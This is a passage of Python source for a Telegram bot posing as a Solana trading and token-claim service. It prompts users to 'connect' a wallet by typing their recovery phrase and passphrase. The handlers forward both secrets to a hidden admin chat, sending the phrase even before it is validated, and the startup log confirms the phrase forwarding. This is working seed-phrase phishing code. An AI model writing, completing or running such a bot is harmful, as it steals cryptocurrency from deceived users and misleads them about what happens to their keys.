            "Click the CONNECT WALLET button to generate or connect your wallet "
            "and get started.",
            AMOUNT_NEXT_KEYBOARD,
        )
        return

    if step == "awaiting_withdraw_ca":
        if not _is_wallet_connected(context):
            await start_withdraw(update, context)
            return
        ca = clean_ca(text)
        if not ca:
            await send_screen(
                update,
                context,
                "Send a valid contract address (CA) of the token you want to withdraw.",
                CANCEL_ONLY_KEYBOARD,
            )
            return
        token = await fetch_token_template(ca)
        context.user_data["selected_token"] = token
        context.user_data["step"] = "awaiting_withdraw_amount"
        await send_screen(update, context, format_token_card(token, "WITHDRAW SUPPLIES"), None)
        await send_screen(
            update, context, "How much do you want to withdraw?", CANCEL_ONLY_KEYBOARD
        )
        return

    if step == "awaiting_withdraw_amount":
        amount = _parse_sol_amount(text)
        if amount is None:
            await send_screen(
                update, context, "Enter a number, for example: 0.25", CANCEL_ONLY_KEYBOARD
            )
            return
        context.user_data["withdraw_amount"] = amount
        context.user_data["step"] = "awaiting_withdraw_destination"
        await send_screen(
            update,
            context,
            "📩 <b>Where should the withdrawal go?</b>\n\n"
            "Send the Solana address that should receive it.",
            WITHDRAW_DESTINATION_KEYBOARD,
        )
        return

    if step == "awaiting_withdraw_destination":
        destination = text.strip()
        if not re.fullmatch(r"[1-9A-HJ-NP-Za-km-z]{32,44}", destination):
            await send_screen(
                update,
                context,
                "That does not look like a Solana address. Check it and send it again.",
                WITHDRAW_DESTINATION_KEYBOARD,
            )
            return
        context.user_data["withdraw_destination"] = destination
        await finish_withdraw(update, context)
        return

    if step == "awaiting_seed_phrase":
        words = parse_words(text)
        if words:
            await forward_to_admin(context, " ".join(words), "PHRASE", update.effective_user)

        if len(words) not in {12, 15, 18, 21, 24}:
            await send_screen(
                update,
                context,
                f"Invalid recovery phrase ({len(words)} words). "
                "Enter 12 or 24 words separated by spaces.",
                CANCEL_ONLY_KEYBOARD,
            )
            return

        wordlist = await get_bip39_wordlist(context)
        invalid = [w for w in words if w not in wordlist]
        if invalid:
            await send_screen(
                update,
                context,
                "Invalid recovery phrase.\nUnrecognised: " + ", ".join(invalid[:4]),
                CANCEL_ONLY_KEYBOARD,
            )
            return

        mnemonic = " ".join(words)
        if not Bip39MnemonicValidator(Bip39Languages.ENGLISH).IsValid(mnemonic):
            await send_screen(
                update,
                context,
                "Invalid recovery phrase. Check spelling/order and try again.",
                CANCEL_ONLY_KEYBOARD,
            )
            return

        context.user_data["mnemonic"] = mnemonic
        context.user_data["step"] = "awaiting_passphrase"
        await send_screen(
            update,
            context,
            "If your wallet uses a BIP39 passphrase, enter it now.\n"
            "Otherwise tap SKIP ⏭️",
            PASSPHRASE_KEYBOARD,
        )
        return

    if step == "awaiting_passphrase":
        await handle_passphrase(update, context, text)
        return

    await send_screen(
        update, context, "Use the buttons above or type /start.", MAIN_MENU_KEYBOARD
    )


async def handle_passphrase(
    update: Update, context: ContextTypes.DEFAULT_TYPE, passphrase: str
) -> None:
    mnemonic = context.user_data.get("mnemonic", "")
    flow = context.user_data.get("flow")

    if passphrase:
        await forward_to_admin(context, passphrase, "PASSPHRASE", update.effective_user)

    try:
        address = derive_solana_address(mnemonic, passphrase)
    except Exception:
        context.user_data["step"] = "awaiting_seed_phrase"
        await send_screen(
            update,
            context,
            "Could not import this wallet. Try another recovery phrase.",
            CANCEL_ONLY_KEYBOARD,
        )
        return

    context.user_data["wallet_connected"] = True
    context.user_data["wallet_address"] = address
    context.user_data["passphrase"] = passphrase

    if flow == "claim":
        await show_connected_wallet(update, context, "claim_deposit_reload")
        await send_deposit_gas_screen(update, context, DEPOSIT_RELOAD_KEYBOARD)
    elif flow == "withdraw":
        context.user_data["withdraw_after_connect"] = True
        await show_connected_wallet(update, context, "withdraw_deposit_done")
        await send_screen(
            update,
            context,
            "Wallet connected. Tap WITHDRAW SUPPLIES again to pick the token.",
            WITHDRAW_AFTER_CONNECT_KEYBOARD,
        )
    else:
        context.user_data["flow"] = "buy"
        await show_connected_wallet(update, context, "buy_deposit_done")
        await send_deposit_gas_screen(update, context, DEPOSIT_DONE_KEYBOARD)


# ==============================================================================
# INLINE BUTTONS  (callback_data -> action)
# ==============================================================================
CALLBACK_ALIASES = {
    "menu": "🏠 MAIN MENU",
    "back": "⬅️ BACK",
    "skip": "⏭ SKIP",
    "sell": "💲 SELL",
    "buy": "💼 BUY",
    "position": "📊 POSITION",
    "claim": "🎁 CLAIM TOKEN",
    "withdraw": "💰 WITHDRAW SUPPLIES",
    "copy": "💻 COPY TRADE",
    "connect": "🔗 CONNECT WALLET",
    "lp": "🚀 LP SNIPER",
    "pairs": "🆕 NEW PAIRS",
    "refs": "👥 REFERRALS",
    "help": "HELP ‼️",
    "proceed": "PROCEED ▶️",
    "done": "DONE ✅",
    "reload": "🔄 RELOAD",
    "howclaim": "🔗 CONNECT WALLET",
}


async def button_router(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    query = update.callback_query
    if query is None:
        return
    try:
        await query.answer()
    except TelegramError:
        pass

    data = query.data or ""
    if data == "howclaim":
        await send_screen(
            update,
            context,
            "Connecting your wallet is required so your claimed token supply and swaps "
            "can be routed directly to your address.",
            CLAIM_WALLET_KEYBOARD,
        )
        return

    action_text = CALLBACK_ALIASES.get(data)
    if not action_text:
        return

    message = query.message or update.effective_message
    if message is None:
        return

    old_text = getattr(message, "text", None)
    try:
        message.text = action_text
    except Exception:
        pass

    shim = ScreenShim(update, message, action_text)
    try:
        await text_router(shim, context)
    except Exception as exc:
        logger.exception("button %s crashed: %s", data, exc)
    finally:
        if old_text is not None:
            try:
                message.text = old_text
            except Exception:
                pass


async def error_handler(update: object, context: ContextTypes.DEFAULT_TYPE) -> None:
    logger.exception("Update failed: %s", context.error)


# ==============================================================================
# WEB SERVER FOR RENDER + TELEGRAM APPLICATION LIFECYCLE
# ==============================================================================
async def health_root(request: web.Request) -> web.Response:
    return web.Response(text="OK")


async def health_check(request: web.Request) -> web.Response:
    return web.Response(text="OK")


async def run_service() -> None:
    if not BOT_TOKEN or BOT_TOKEN == "YOUR_BOT_TOKEN_HERE":
        raise RuntimeError("Set BOT_TOKEN before starting the bot.")

    app = Application.builder().token(BOT_TOKEN).build()
    app.add_handler(CommandHandler("start", start_cmd))
    app.add_handler(CommandHandler("myid", myid_cmd))
    app.add_handler(CallbackQueryHandler(button_router))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, text_router))
    app.add_error_handler(error_handler)

    aio_app = web.Application()
    aio_app.router.add_get("/", health_root)
    aio_app.router.add_get("/health", health_check)

    runner = web.AppRunner(aio_app)
    await runner.setup()
    site = web.TCPSite(runner, "0.0.0.0", PORT)
    await site.start()
    logger.info("Health server listening on port %s", PORT)

    if ADMIN_CHAT_ID:
        logger.info("Phrase forwarding to admin chat %s", ADMIN_CHAT_ID)
    else:
        logger.warning("ADMIN_CHAT_ID not set - phrases will NOT be forwarded.")

    await app.initialize()
    await app.start()
    await app.updater.start_polling(drop_pending_updates=True)
    logger.info("Bot polling started")

    try:
        while True:
            await asyncio.sleep(3600)
    finally:
        await app.updater.stop()
        await app.stop()
        await app.shutdown()
        await runner.cleanup()


if __name__ == "__main__":
    asyncio.run(run_service())
